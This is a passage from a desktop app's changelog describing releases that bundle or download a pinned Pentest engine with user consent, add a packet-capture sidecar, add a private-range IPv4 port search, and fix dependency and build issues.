  `arbitrary`/`derive_arbitrary`, adding `typed-path`. Nothing else moves, and `Cargo.toml` already accepts
  any 2.x of the plugin. No Dependabot PR existed for this: the advisory is newer than its last run.
- Checked locally: `cargo clippy --locked --target x86_64-pc-windows-gnu --all-targets -- -D warnings` and
  the Linux clippy pass with the new lockfile.

## 1.33.1 - Take etherparse 0.21 for the capture sidecar, naming the ARP and IGMP packets it now decodes

- Dependabot's #169 moves `etherparse` 0.14.3 → 0.21.0 in `src-tauri/traffic-capture`. On its own it does
  not compile: 0.21 decodes ARP as a network layer (`LaxNetSlice::Arp`) and IGMP as a transport
  (`TransportSlice::Igmp`), and `parse.rs` matched both enums exhaustively without them (E0004).
- **ARP** gets its own arm and keeps the row it had: the Ethernet addresses, named ARP. Before 0.21 it
  never reached the network layer and was named from its EtherType, which still covers the cooked and
  VLAN cases.
- **IGMP** is now named IGMP, beside ICMPv4 and ICMPv6, with its IPv4 addresses; under 0.14 it showed as
  plain IPv4.
- Two tests build a real ARP request and an IGMP membership query. With either arm emptied, three tests
  fail, including the existing ARP one, since 0.21 decodes its zero-filled payload as ARP too.

## 1.33.0 - Install the Pentest engine on first use, with the person's consent, where the signed app cannot start the one it carries

A Mac running 1.32.3 (28/10/2026) showed, in Help → About, `saiu com erro 255: [PYI-12883:ERROR] Failed to load Python shared
library /var/folders/2d/7pngpxv51…`. The engine was inside the app and could not start there: it is a PyInstaller one-file
program that unpacks its own libraries into a temp folder at every start, and the same file starts fine outside the bundle
(`stage-pentest.mjs` runs it on the build machine before bundling it). The likely cause is library validation under the
hardened runtime, which refuses libraries that do not carry the app's Team ID; it is not proved, because the system's own
reason came after the path and the 80 characters kept by 1.32.3 ended inside it. The build guard added in 1.32.3 did not
keep that app from being installed on that Mac, and whether it ran there is not known.

Repairing the bundled copy would mean weakening the app's library validation for everything it loads, or building the engine
with the app's signing identity. This takes the other road: the app gets the engine the way it already gets anything else it
does not carry, by asking.

- **A second place the engine can come from.** `code_bridge/pentest/engine.rs`. The engine is the copy this app installed under
  its own data folder (`<app data>/pentest-engine/<version>/pentest`) when there is a verified one, otherwise the one beside
  the executable, otherwise none. Every Pentest use goes through that one choice (`engine_path`, `compatibility::require`, the
  About rows). A copy counts only if it is a plain executable file (not a link) with exactly the pinned length and SHA-256,
  checked at each use and cached on length and modification time, because the folder belongs to the person's account and
  anything running as them could rewrite it. A rewritten copy is not run, and the bundled one is used.
- **Offered, never done silently.** `pentestCompatibility` now carries `engine: {source, installable, version, bytes}`, only
  fixed words and numbers from the pin (no path, URL or checksum). `installable` is true only when the engine in use fails the
  check and the pinned copy is not already the one in use (downloading it again would fail the same way). The page can call the
  new `pentestInstallEngine`, which only asks: a native dialog the page cannot answer names the file, its size, the version, the
  source, the destination and the start of the SHA-256. Declining changes nothing. No administrator rights are involved. A
  failure is explained in a native dialog (what failed, never text that came from the network) and leaves nothing installed;
  the page gets one of `E_PENTEST_INSTALL_DECLINED`, `_UNAVAILABLE`, `_BUSY` or `_FAILED`.
- **What makes the download safe.** What is fetched is fixed at build time: the release, file name, SHA-256 and exact size come
  from `pentest-engine.json` (which now pins `bytes` for each asset). The URL is the pinned GitHub release only; redirects are
  followed by hand, up to 4, https only and only to `github.com` or `*.githubusercontent.com`. The body is cut at the pinned
  length while it is read, and its SHA-256 must match. It is built in a scratch folder beside the destination, must answer
  `--fork-version` with the pinned version, and is moved into place only then; a failed install removes the scratch folder and
  leaves a copy that worked before untouched. The engine folder is created owner-only (`0700`) even if something else created
  it first. One install at a time.
- **macOS no longer bundles the engine by default.** `scripts/pentest-bundling.mjs` is the policy: Linux yes, macOS only with
  `SHVIA_BUNDLE_PENTEST_ON_MAC=1`, Windows never. An engine named with `--pentest`, `--from` or `$SHVIA_PENTEST_BIN` is always
  bundled, and a macOS build that carries one still has to start it from inside the built `.app` (the 1.32.3 guard). A Mac build
  without it removes any stale staged engine and says so.
- **About says where the engine is from** (`v1.2.43 (instalado)`, `(empacotado)`, `não instalado`) and keeps 200 characters of
  what the engine wrote to stderr instead of 80.
- Proved with real processes and a real local HTTP server: the pin for every platform and each malformed pin; a good install
  landing in the pinned place with the right modes and cleaning older leftovers; a download too short, too long (announced and
  unannounced), with other bytes of the same length, a 404, a file that exits 255 with a PyInstaller-style line, one that
  answers another version, one that is not a program; redirects followed, refused to another host (a real server there that must
  never be asked), looping, and refused over plain http; an endless body cut at the pinned length; the order of preference and a
  forged copy losing to the bundled one. Twelve reversions of the new code were run: eleven red on the exact test, and the twelfth
  (the length check in `installed_in`) is equivalent by construction, a shortcut for a hash that already refuses other sizes. The
  staging proof gained the manifest sizes, the platform table and the script run as a Mac, with five reversions, all red.
- Not measured: a real Mac. Whether the downloaded copy starts when the hardened app launches it as a child process is the one
  link no test here can show; the staging step proves the file starts outside the app, and the install ends by running it, so a
  copy that does not start is never kept and its cause reaches the person. The native dialogs are not driven by any test, and the
  download from GitHub itself was not run (the pinned sizes and SHA-256 match the digests GitHub reports for the release, read on
  28/10/2026).

## 1.32.3 - Say why the Pentest engine did not start, and refuse a macOS build whose engine does not

The first Mac to install the Desktop with the engine bundled (28/10/2026) showed "Motor do Pentest: não informou a versão"
in Help → About. The engine was in the app (the build stages it only after downloading it, checking its SHA-256 and running
it), so the installer was not the problem: it did not start inside the installed app. Two things made that impossible to
tell apart from everything else, and this fixes both. The repair itself (starting the engine on a Mac, or offering to install
it with the person's permission) is a separate change: this one makes the failure name itself and keeps a broken build from
being produced.

- **About names the cause.** The probe used to turn every failure (the system would not start the file, no answer inside
  20 s, killed by a signal, an error exit, unreadable output) into the same sentence. It now keeps the cause and the row says
  it: `encerrado pelo sistema (sinal 9)`, `não respondeu em 20 s`, `saiu com erro 255: <first line the engine wrote to
  stderr>`, `o sistema bloqueou a execução`, `arquivo não encontrado`, `formato de arquivo inválido`, `resposta ilegível`.
  What the engine wrote is stripped of control characters and of anything that could close a JS string or open a tag, and
  cut at 80 characters. The page still receives the one code it already translates (`E_PENTEST_VERSION_UNKNOWN`), so nothing
  changes there. Proved with real processes (`kill -9`, `exit 3`, a stderr line, `sleep` past the deadline, a missing file,
  a file without the execute bit) and by three reversions, each red on the exact value.
- **The macOS build guard runs every time.** `verify_macos_engine` in `build-local.sh` only ran in signed builds, and with no
  standalone `.app` it printed "try it in the installed app" and let the build through. It now starts the engine inside the
  built `.app` in every macOS build that carries it, the way the app does (stdout only, the same 20 s deadline), and the build
  does not finish if the engine does not print a version; it says whether the engine hung, was ended by a signal or exited with
  an error, and what it wrote. A build with no `.app` (a `--bundles dmg` one) is refused as well, because the engine could not
  be shown to start. `npm run prova:motor-no-mac`, in CI, runs the real function against fake engines. Writing it caught a
  defect in the guard itself: a status above 128 was reported as a signal, so `exit 255` read as "signal 127"; signals stop
  at 64.
- Not measured: a real Mac. The guard and the About sentences are proved on Linux with shell fakes; whether the real engine
  starts inside a signed `.app` is exactly what the next macOS build will report.

## 1.32.2 - Show the Pentest engine in Help → About: the build this Desktop requires and the one found beside it

The page said "Detected: Desktop 1.32.1; Pentest not detected" and nothing told the person why. The About dialog now has two
rows that answer it.

- **Pentest engine** is what is actually beside the executable: `v1.2.43 (empacotado)` when `--fork-version` answers, and
  otherwise the reason in plain words — `não incluído neste build` (`E_PENTEST_NOT_BUNDLED`: the installer was packaged
  without an engine, which is what a build gets while the pinned Release does not exist), `versão não suportada`
  (`E_PENTEST_TOO_OLD`), `não informou a versão` (`E_PENTEST_VERSION_UNKNOWN`). On Windows it says the engine is not offered.
- **Pentest exigido** is the engine this Desktop is made to carry: the `version` in `pentest-engine.json`, the file the
  installer's stage script pins and SHA-checks, read at compile time so the dialog cannot drift from what ships. The row is
  left out where the engine is not offered.
- The probe takes seconds (a one-file engine that unpacks itself on each call, plus Gatekeeper on a first macOS launch), so
  the dialog opens at once with `verificando…` and a background thread fills the row in; a dialog closed in the meantime is
  simply not there to update. Nothing runs on the UI thread, and an absent engine needs no probe at all.
- **Copiar** carries both: `Motor do Pentest: v1.2.43 (empacotado) · exigido v1.2.43`, for a support report.

Proved by 4 new unit tests (the dialog's version is the pin's, each failure has its own line, nothing in any line can close a JS
string, an absent engine answers without a probe) and by rendering the real modal in Chromium in three states.

## 1.32.1 - Document packet capture as it works now, and record why it is built this way (ADR-045)

- `docs/TRAFFIC/README.md` is rewritten: it still said the sidecar "was never compiled" and that `pkexec`/`osascript` were never run.
  It now gives the sidecar's contract line by line, the bridge actions, the permission model per OS (Linux group-limited, macOS
  and Windows honest about what the app does not do), packaging, and two lists: what was measured on Linux with real packets and
  what was not (the grant on a real interface, the app with its dialog and page together, macOS, Windows, a real `.deb`). It
  records how the two halves were checked against each other (the page rendered in Chromium with the real bridge script and the
  sidecar's real output) and that the running app was not.
- ADR-045 records the decisions that are not obvious from the code: a separate program holds the capability, it lives as long as its
  stdin, every capture needs a native yes, what is captured stays here, the grant is for one binary and one group, Windows does not
  bundle it yet.
- `docs/funcionalidades.md`, `docs/build.md` (the sidecar's row), the mirrored `CLAUDE.md`/`AGENTS.md` (the list of sidecars) and
  `.continue/estado-atual.md` follow.

## 1.32.1 - Say why a capture permission was not granted, with a code the page translates

- `trafficRequestPermission()` answers `{granted, status, reason?}`; when nothing was granted, `reason` is `needs_chmodbpf` (macOS:
  the device access Wireshark's helper sets up), `needs_npcap` (Windows) or `cancelled` (Linux: the polkit prompt was dismissed or
  refused). Without it the page could only say "not granted" — and on macOS the whole instruction (what to install) was in a free-text
  message the page, by design, never renders. The page turns each code into its own next step from fixed strings and fixed links, so
  nothing the native side sends is shown or followed. `public/js/traffic.js` (SHVIA-WEB) reads it.
- `trafficPermissionStatus` no longer carries `message`/`url` in the shim's documented answer: the page never read them.

## 1.32.1 - Bundle the capture sidecar on Linux and macOS only, and build, test and lint it in CI

- **Declared per platform.** `traffic-capture` was in the base `tauri.conf.json`, which Windows also reads, so a Windows build would
  have required a binary that cannot be built there (the Npcap SDK). It is now in `tauri.linux.conf.json` and
  `tauri.macos.conf.json` beside `anna` and the Pentest engine; the base declares only `anna` again. The `.deb`/`.rpm` depend on
  `libpcap0.8`/`libpcap`. The AppImage cannot be granted capture (its files sit on a read-only mount); the docs say so.
- **Staged by the release build.** `build-local.sh` never staged it, so a release build either failed on the missing file or shipped
  without it silently. It is step `[D7]` (`--no-traffic` skips it), and the `externalBin` list is built from what is staged so any of
  the three sidecars can be absent without dropping the others. `stage-traffic-capture.mjs` runs the binary once
  (`--list-interfaces`) before staging, so one that cannot load (libpcap missing on the build machine) is never bundled, and does
  nothing on Windows.
- **The proofs follow.** `prova:sem-anna` checks every combination of the three sidecars with and without the updater key (16 cases
  derived from the combination, never read from `build-local.sh`); `prova:pentest` expects the three-entry list on Linux and macOS.
- **CI compiles the crate.** Nothing built or tested the sidecar before (only empty stand-ins). The Linux job installs `libpcap-dev`
  and runs its tests and clippy, the macOS job does the same (where its macOS-only code compiles), and a second `cargo deny` step
  checks its own lock against the app's policy (run locally first: advisories, bans, licenses and sources ok). The Windows jobs lose the
  sidecar stand-in. These steps have not run on GitHub: Actions is locked for this account.

## 1.32.1 - Define the six traffic methods in the shim and start a capture only after the person's yes

The shim defined none of the six `traffic*` methods (the earlier commit only set `recursos.captura` and listed their names in a
comment), so the page saw a Desktop that "could capture" and could call nothing: with the real shim the page had `captura: true`,
no methods, and a Start button that did nothing. The two halves passed their own tests and never met.

- **The shim defines them**, with their contract written next to them, and the answers match what `public/js/traffic.js` reads: an
  array of interfaces with a `name`, a permission probe that takes an optional interface, `traffic_packet` events with `id`,
  `time` and `hex`.
- **`trafficStart` waits for the sidecar to say the device is open** and rejects `E_CODE: text` when it is not (permission denied,
  invalid filter, unknown interface, busy, declined). The earlier version answered "started" at once, so a bad filter or a
  missing permission left the page on "Capturing…" forever. A sidecar that ends by itself (size cap, write error, killed) tells
  the page with `traffic_status`/`traffic_error` and the capture becomes "stopped" with its file kept.
- **The person allows each capture.** `trafficStart` shows a native confirmation naming the interface and the filter (page-controlled
  text is quoted, stripped of control characters and bounded), like the assessment and IPv4 Search do; the bridge token only
  proves who is asking. A page replaced while the dialog is open starts nothing.
- **Stop, Export and the file's life.** Stop closes the sidecar's stdin and waits up to 3 s for it to finish before killing it. Export
  works while capturing and after Stop (it answered "nothing captured" after Stop) and copies only whole packet blocks. The file is
  `0600` in the app's cache folder (it was `0644` in `/tmp`), is replaced by the next capture, and is deleted when the page that
  started it is replaced, its window closes or the app quits (`release`, wired into the page-load hook, window destruction and
  `RunEvent::Exit`); leftovers of a crashed run are removed at the next start.
- **Permission.** Linux: one polkit prompt makes the sidecar `root:<your group>` `0750` with `cap_net_raw,cap_net_admin` (paths
  travel as positional parameters of a fixed script; capabilities on a world-executable file would let every local user capture),
  and the answer is the probe's result after the attempt, never what the attempt hoped for. macOS: the earlier plan assumed an
  `access_bpf` group exists on every Mac (it does not; Wireshark's installer creates it) and its `$(whoami)` would have run as
  root; the app now says what to install instead of running an unverified privileged command. The `unused variable: bin` that
  failed the macOS and Windows jobs is gone with that code.
- **The whole flow runs against the real sidecar.** `scripts/traffic-e2e.sh` runs two `#[ignore]`d tests inside a throw-away network
  namespace (no sudo, no real interface): refused starts leave no file; five UDP datagrams arrive as five rows with their payload in
  the hex; Stop keeps the file; the exported file is section header, interface description, five packet blocks, `0600`; replacing
  the page deletes it; killing the sidecar from outside tells the page (`engine_exited`) and keeps the file exportable.
  `lib.rs`'s page-load ruler still holds (the added comment is one line, because that ruler reads a fixed window of the hook).

## 1.32.1 - Give the capture sidecar a valid pcapng, a stop that works and rows with hex

The sidecar of the two earlier commits of this branch (1.31.0 and 1.31.1, never released) had never captured a packet. Run
against real traffic, its first packet killed it (`could not write to the capture file; stopping`), and the rest of it had the
defects below. Everything here is `src-tauri/traffic-capture`; the bridge is the next commit.

- **A valid pcapng.** `pcap-file` writes only the section header and refuses a packet whose interface was never described, so
  the file now gets its interface description block. It also writes times in nanoseconds and the file did not say so, which
  made every date a thousand times too large; the description now declares it. Found by reading the file back with libpcap,
  a reader independent of the one that wrote it: same packets, same bytes, same times.
- **A stop that works.** libpcap's read timeout cannot be relied on (measured: an idle `pcap_next_ex` did not return in 8 s with
  a 100 ms timeout), so a blocking loop never saw a stop request. The loop is non-blocking and sleeps 10 ms when idle. The
  sidecar lives exactly as long as its stdin: closing it asks for a stop (it finishes the file and reports `stopped` with the
  reason and libpcap's drop count), and a dead parent closes it too, so a crashed app never leaves a capture running.
- **A start that says so.** `started` is printed only once the device is open, the filter compiled and the file created; a refusal
  is one line with a code (`E_CAPTURE_PERMISSION_DENIED`, `E_INTERFACE_UNAVAILABLE`, `E_CAPTURE_FILTER_INVALID`,
  `E_CAPTURE_WRITE`) and leaves no file behind.
- **Rows the page can read.** Each row has `id`, a Wireshark-style `time` (seconds since the first packet), and a hex dump of the
  first 512 bytes. The summary names TCP flags with seq/ack/win and ARP, VLAN and LLDP frames, and decodes BSD loopback, raw IP
  and Linux cooked (v1 and v2) framings, with the tolerant parser so a frame an offloading NIC left with IPv4 length 0 still
  shows what it is. A flood shows at most 100 rows per 100 ms and counts the rest (`notShown`); the file has every packet.
- **The file.** Created `0600` and never overwriting; flushed every tick, with `flushed` saying how many bytes end on a packet
  boundary (what Export may copy while capturing); capped at `--max-bytes` (512 MiB), after which the capture ends with
  `reason: size_limit` and the file stays exportable.
- **Strict arguments.** Every value comes from a page, so each flag takes exactly the next token (an interface called `--out` stays
  an interface), unknown or repeated flags are errors, and the interface must be one libpcap itself lists.
- `--list-interfaces` answers `{id, name, description, isUp, isLoopback}` (addresses in the description; the adapter's own name on
  Windows), up interfaces first; `--check-permission` needs no interface, because the capability is the binary's.
- Measured: 21 unit tests (including the pcapng round trip read by libpcap), clippy `-D warnings`, and real captures on `lo`
  inside a throw-away network namespace (no sudo): a UDP+TCP exchange as 16 rows with flags and hex, a filter that kept exactly
  the 3 matching packets, an invalid filter refused with no file left, a flood of 254,500 datagrams captured whole (254,503
  packets in a file libpcap accepts) with 1,520 rows delivered and nothing dropped by the kernel.

## 1.32.1 - Bring the IPv4 Search and Pentest-engine commits into the Traffic branch

- Merges `feat/bundle-pentest-engine` (which carries `feat/ipv4-search`, 1.31.0, and the Pentest engine in the installer, 1.32.0)
  into `feat/traffic-capture` so Traffic is built on what will be on `master` before it. The Traffic work, version 1.31.x on this
  branch and never released, becomes 1.32.1: the engine's 1.32.0 may not be passed by anything that ships without the engine.
- Conflicts were mechanical and resolved without a rewrite: the six version carriers, the CHANGELOG (this entry above the stack's),
  the two sidecar stand-ins in `ci.yml` and `plataformas.yml`, `package.json`'s stage scripts, the `recursos` line and comment in
  the shim (`varreduraIPv4` and `captura` both stay) and the bridge's `match` arms (IPv4 Search's and Traffic's both stay).
  No Traffic behavior changes in this commit; the next ones make it work.

## 1.32.0 - Ship the Pentest engine inside the installer on Linux and macOS, and call it Pentest in the native bridge

Reported on 23/10/2026 with a screenshot: the Pentest page said "Quick start needs Desktop 1.30.5 and
Strix 1.2.42 … Detected: Desktop 1.30.5; Strix not detected" on a Desktop that was at 1.30.5. Both halves
were true. The engine was a separate program the Desktop expected to find on the machine, and the installer
did not carry it, so a Desktop with the right version still had nothing to run. Updating the Desktop now
updates the engine, the way `anna` has always travelled.

- **The engine is a bundled sidecar.** `scripts/stage-pentest.mjs` stages it into
  `src-tauri/binaries/pentest-<target triple>` and Tauri installs it beside the executable (`Contents/MacOS/`
  on macOS, `/usr/bin/` in the `.deb`: measured, the `.rpm` and the AppImage were not built). It comes from `--from`, `SHVIA_PENTEST_BIN` or the release pinned in
  `pentest-engine.json` (a version and one SHA-256 per platform, taken from the fork's Release). There is **no lookup on
  PATH**: `motores::bundled_bin` finds the file beside the executable and nothing else, so a program with the
  same name elsewhere on the machine is never run. A file that is there and wrong fails the build (a hash that
  differs from the pinned one, an engine that does not run or answers a version other than the one pinned or
  below the floor); an absence does not (no network and no cache, no asset for the platform), and it removes
  an engine staged by an earlier build instead of bundling it.
- **Per platform.** The controlled profile is refused on Windows, so `externalBin` lists the engine only in
  `tauri.linux.conf.json` and `tauri.macos.conf.json`; the Windows build and its CI stand-ins are unchanged.
  `build-local.sh` gets `--pentest <path>` and `--no-pentest`, builds the `externalBin` list from what is
  staged (an empty list for one missing file would drop the other sidecar), and `--no-anna` no longer deletes the
  folder that holds the engine.
- **A build with no engine says so.** The refusal is `E_PENTEST_NOT_BUNDLED`, told apart from an engine that is
  too old or does not answer, so nobody is sent to "update Pentest" when the fix is a different installer.
- **The probe waits 20 s, not 5.** A one-file engine unpacks itself on every start: `--fork-version` takes about
  2.6 s on Linux, cold or warm (measured on the real binary), and a first launch on macOS also waits for
  Gatekeeper.
- **Pentest is the name, wherever a person reads it.** The native summary reports `pentestVersion` (was
  `strixVersion`), the refusal codes are `E_PENTEST_TOO_OLD` / `E_PENTEST_VERSION_UNKNOWN` (were `E_STRIX_*`),
  the history snapshot sent to the WEB carries `pentest_version`, and every message and consent text says
  Pentest. The engine's own file format keeps its names (`strix_runs/`, and `strix_version` in `run.json`):
  they are recorded in runs already on disk, and `code_bridge/pentest.rs` names them once. **Deploy the WEB
  first**: a WEB older than this change reads none of the new names.
- 🔴 **Not verified: a signed macOS build.** The engine is a PyInstaller one-file build, its libraries are signed
  ad hoc, and the hardened runtime can refuse libraries that do not carry the app's Team ID. No Mac was
  available. `build-local.sh` therefore runs `Contents/MacOS/pentest --fork-version` from inside the signed
  `.app` and stops the build, with the explanation, if it does not print a version; the two ways out (build the
  engine on the Mac with `--codesign-identity`, or add `com.apple.security.cs.disable-library-validation`, which
  weakens library validation for the whole app) are in `docs/build.md`, and neither is applied.
- Checked: `cargo clippy -D warnings` and the 43 Pentest tests; the real Linux binary built from the fork
  (`--fork-version`, `--inspect-web-authorization`, `-n --web-authorization`, `view`, the certificate bundle in the
  archive) staged by the script and run; `npm run prova:pentest` against a local HTTP server for each way a
  wrong engine could get in; the resolver and the `NOT_BUNDLED` refusal each shown to fail their test with the
  code reverted.
- **The pin: Pentest 1.2.43** (`pentest-engine.json`, 27/10/2026). The four binaries come from the fork's
  `Pentest binaries` run 39984194123 of 23/10/2026, built from `047cc8cb` on samirhvbr/strix#37; the two
  commits after it on that branch change the workflow, the docs, a test and `package_pdf.py`, the server-side
  PDF renderer the engine does not run. They are pinned before the `shvia-v1.2.43` Release exists, because
  GitHub Actions is locked for billing since 26/10/2026 and the fork's workflow cannot publish it; the owner
  attaches these same four files and their `SHA256SUMS` to that Release by hand. Until then the pinned
  download fails and a build goes on without the engine, as an absence always does. Measured here: the Linux
  x86_64 binary answers `--fork-version` with `1.2.43`, and `stage-pentest.mjs` downloads it from a local
  server standing in for the Release, checks its SHA-256 and bundles it.
- **The Windows clippy job compiles the engine's names without a use.** `ENGINE_BIN`, `ENGINE_RUNS_DIR` and
  `ENGINE_VERSION_FIELD` silenced their unused-warning only off `any(unix, test)`, and every use is Unix-only,
  so `--all-targets` on `x86_64-pc-windows-gnu` (a Windows test build) failed with three `dead_code` errors on
  the cicd watcher. The condition is now `unix` alone. That job's command, run here, failed before the change
  and passes after it.

## 1.31.0 - Add IPv4 Search: scan one private range for open ports from this computer, behind a native confirmation

The Network module gets a tool that answers "which address on this /22 has port 8006 open?". The page asks through two new
bridge actions (`ipv4SearchStart`, `ipv4SearchStop`, declared as `recursos.varreduraIPv4`) and the shell does the work — the
server never sees the range, the ports or the result.

- **What a probe is.** One TCP `connect()` with a time limit, dropped when accepted; no byte is sent. `open` (accepted),
  `closed` (refused: the host is alive), `filtered` (no answer in time). An address is *found* when any probe was `open` or
  `closed`; one that only times out is "no answer", never "down".
- **Two passes.** Pass 1 tries eight ports on every address (the person's first four, then the common ones); pass 2 tries the
  rest only on the addresses that answered. `probeAll` skips the shortcut. With no ports it is discovery only.
- **Limits enforced natively** (`code_bridge/ipv4_search.rs`): private ranges only — RFC1918, CGNAT, `198.18.0.0/15`, the same
  classes as the WEB's `DestinationPolicy` — and a public range is refused, not confirmed; loopback/link-local/multicast never;
  at most a /16, 1,024 ports and 1,000,000 first-pass probes; 200–5,000 ms per connection; one scan at a time; a native
  dialog that shows the normalised range, the ports (and, when the person typed some, the common ones pass 1 also tries on
  every address, and the rest it tries only where something answered) and the most attempts it can make. A new document, a closed window or a
  quit cancels the scan; a new document while the dialog is open makes the answer start nothing. `ipv4SearchStop` stops
  only the scan its own window started.
- **Descriptors.** Up to 128 probes at once; the process's descriptor limit is raised when allowed (a macOS GUI app starts at
  256, shared with the webview), and the count falls back to 64 or 32 when it is not. Running out of descriptors is an
  `error`, never read as `filtered`.
- **Windows.** A SYN answered by a reset makes Windows send it again, twice, and report "refused" about two seconds later,
  so inside the default 800 ms a closed port would read as `filtered`. The probe turns SYN retransmission off for its own
  socket (`SIO_TCP_INITIAL_RTO`), which makes the reset final; the `Windows MSVC` job's loopback test is what checks it.
  `socket2` sits in the Windows dependency section, so it joins Dependabot's `ignore` list like the other per-OS crates.
- **Proved** by 33 unit tests: the parsers over malformed input, the policy (including that a /16 never straddles two zones,
  over all 65,536 blocks), the two passes on a scripted network, cancellation, the events and report, the one-slot rule, the
  real probe against listening and non-listening loopback sockets, and 72 vectors shared with SHVIA-WEB's page parser
  (`ipv4_search_vectors.json` here, `docs/NETWORK/ipv4-search-vectors.json` there: each side is tested against its own
  copy, so changing one without the other is a visible edit in both repositories). **Not measured:** a scan across a real network with
  dropping hosts, and the macOS/Windows builds of this module.

Docs: `docs/code/IPV4-SEARCH.md`, ADR-044, `docs/funcionalidades.md` (Phase 11).

## 1.30.10 - Take the Tauri 2.12.5 patch group, with rust-ini held at 0.21.1 so the Linux build compiles

- Dependabot's cargo-patch-minor group (#158) moves `tauri` 2.12.2 → 2.12.5, `tauri-build` 2.7.3 →
  2.7.4, `libc` 0.2.190 → 0.2.191, `tauri-plugin-single-instance` 2.5.3 → 2.5.4 and
  `tauri-plugin-deep-link` 2.6.1 → 2.6.2 (with `tauri-codegen`/`-macros` 2.7.4, `tauri-runtime`
  2.12.2, `tauri-runtime-wry` 2.12.3, `ico` 0.6.0, and the second `png` gone). As in #147, it
  failed the Linux `Provas` job with E0063: deep-link 2.6.2 builds `ini::ParseOption` with two
  fields and the locked `rust-ini` 0.21.3 has four.
- 1.30.5 only looked upward (0.21.2 yanked, 0.21.3 the newest). Downward works: `rust-ini`
  0.21.1 has exactly the two fields deep-link 2.6.2 sets, and deep-link (`^0.21`, Linux only) is
  its only dependent here. `cargo update -p rust-ini --precise 0.21.1` adds `trim-in-place`
  0.1.8 (MIT), which 0.21.1 depends on.
- A plain `cargo update` would take `rust-ini` back to 0.21.3 and break the Linux build again;
  the comment above `tauri-plugin-deep-link` in `Cargo.toml` says so.
- Measured on Linux, locally (GitHub Actions cannot run while the account is locked):
  deep-link 2.6.2 with 0.21.3 fails with the same E0063; with 0.21.1, `cargo check`, `cargo
  clippy --all-targets -D warnings` (Linux and cross-compiled Windows GNU), `cargo test --locked`
  and `cargo deny check` pass. macOS and Windows MSVC were not run.

## 1.30.9 - Ignore superseded connection probes while changing servers

- Opening the server form now invalidates connection checks already in flight.
  Their late replies can no longer close the form or navigate away while the user
  edits the address. Saving a different address waits for that server's own probe;
  canceling resumes the appropriate connection or automatic retry.
- Manual retries also supersede older checks. The bootstrap regression suite runs
  the actual TypeScript event handlers with controlled native replies and timers,
  covering startup, automatic retries, address changes, cancellation and deep links.
  Eight cases failed before the fix; all ten now pass. CI runs this suite after
  installing the existing frontend dependencies. Native WebView acceptance is separate.

## 1.30.8 - Reach configured servers at IPv6 literal addresses

- The startup TCP probe passed the bracketed IPv6 host from the URL parser to DNS
  resolution. A listening server at `http://[::1]:8000` therefore appeared offline
  and the shell never navigated to it, even though the address passed validation.
- Resolve socket addresses through the parsed URL so IPv6 literals retain their
  address type. Domain names, IPv4, explicit ports and scheme defaults keep their
  existing behavior; the probe still measures TCP reachability only.
- Add real loopback-listener regressions for IPv6, IPv4 and localhost, plus refusal
  of a port without a service. The IPv6 regression fails on the previous code.

## 1.30.7 - Release the Codex message queue when turn startup is rejected

- A JSON-RPC error response to `turn/start` previously left the runner waiting for
  `turn/completed` from a turn that had never started. Later messages stayed queued,
  and stdin EOF could not end the process. The runner now reports the original error
  once, finishes that host message and releases the queue without retrying it.
- `codex-runner/ciclo.test.mjs` reproduces the rejection through the real runner and
  a local app-server stand-in, verifies that the next queued message completes and
  checks clean exit on EOF. The regression timed out before the fix. It requires
  neither account access nor inference; installed-app acceptance is separate.

## 1.30.6 - Take the patched rustls-webpki, webpki-root-certs and tokio and write down why the zip and zbus advisories stay: `cargo deny` is green again

`cargo deny` has been the last red step of the `Provas` job on `master` since 18/10/2026 (every completed run
from `1fab95de` to `236b2ea3`; the `cargo test` failure that sat in front of it was fixed in 1.30.5).
RustSec published nine advisories against six crates that were already locked, so the red is newer
than the code (measured 23/10/2026 with `cargo deny check advisories`, the command the workflow runs):

- **Fixed by moving the lockfile** (`cargo update -p`, semver-compatible, nothing else moves):
  `rustls-webpki` 0.103.15 → 0.103.16 (RUSTSEC-2026-0382, distrusted intermediates accepted),
  `webpki-root-certs` 1.0.9 → 1.0.11 (-0383, distrusted emSign intermediates) and `tokio`
  1.52.3 → 1.54.1 (-0386, `AsyncFd::new` violates I/O safety).
- **`zip` 4.6.1, three extraction advisories (RUSTSEC-2026-0367/-0368/-0369, fixed in zip >= 9):
  ignored, with the reason written in `deny.toml`.** The only path to `zip` is
  `tauri-plugin-updater` 2.14.0 (the latest 2.x; 3.0.0 is an alpha), which pins zip 4 and calls
  `ZipArchive::extract` once, in its Windows install path, on bytes it has already verified
  against the minisign public key. The flaws need a malicious archive (SUID/SGID bits, a symlink
  that leaves the destination), and an archive that passes our signature check is one we signed.
  The entry names what to re-check: the block goes when the plugin takes zip >= 9.
- **`zbus_names`, `zvariant`, `zvariant_derive` (RUSTSEC-2026-0371/-0370/-0372): ignored.**
  Unmaintained since they were merged into zbus 6; no flaw is reported. They are the Linux D-Bus
  layer under `tauri-plugin-notification`, `-single-instance` and `-opener`, so moving needs those
  plugins to move first.
- **Five stale ignores removed**: the `unic-*` entries (RUSTSEC-2025-0075/-0080/-0081/-0098/-0100)
  matched no crate any more, and cargo-deny reported each as `advisory-not-detected`; the file's
  own rule is that an ignore which matches nothing reads as a decision and guards nothing.

`cargo deny check` (advisories, bans, licenses, sources), `cargo test --locked` (339 passed, 2
ignored) and `cargo clippy --locked --all-targets -- -D warnings` pass locally. The other red on
PR #151 (macOS and Windows: `unused variable: bin`) is in that PR's own code, not here.

## 1.30.5 - Pin two Tauri plugins back so the Linux build compiles again

- The cargo-patch-minor Dependabot group (#147) raised `tauri-plugin-deep-link` to 2.6.2 and
  `tauri-plugin-single-instance` to 2.5.4. On Linux, 2.6.2 builds `ini::ParseOption` with only
  `enabled_quote` and `enabled_escape`, but the locked `rust-ini` 0.21.3 has two more fields
  (`enabled_indented_mutiline_value`, `enabled_preserve_key_leading_whitespace`), so the crate
  fails with E0063 and `tauri build` stops after about 17 seconds. macOS and Windows compile
  because that code is `#[cfg(target_os = "linux")]`; the `Provas` job, which runs on Linux,
  has failed at its `cargo test` step on master since that merge (before it, only the
  later `cargo-deny` step was red). `rust-ini` cannot be moved instead: 0.21.2 is yanked
  and 0.21.3 is the newest release.
- `Cargo.lock` goes back to `tauri-plugin-deep-link` 2.6.1 (which does not touch `ParseOption`)
  and `tauri-plugin-single-instance` 2.5.3 (2.5.4 requires deep-link `^2.6.2`). Nothing else
  changes: four lines of the lockfile plus the version carriers. `cargo check --locked
  --all-targets` passes on Linux.
- Dependabot will propose 2.6.2 again; do not merge it until `tauri-plugin-deep-link` stops
  building `ParseOption` field by field or `rust-ini` is pinned to a release that matches.

## 1.30.4 - Native consent accepts a scope-only authorization, not just the controlled profile

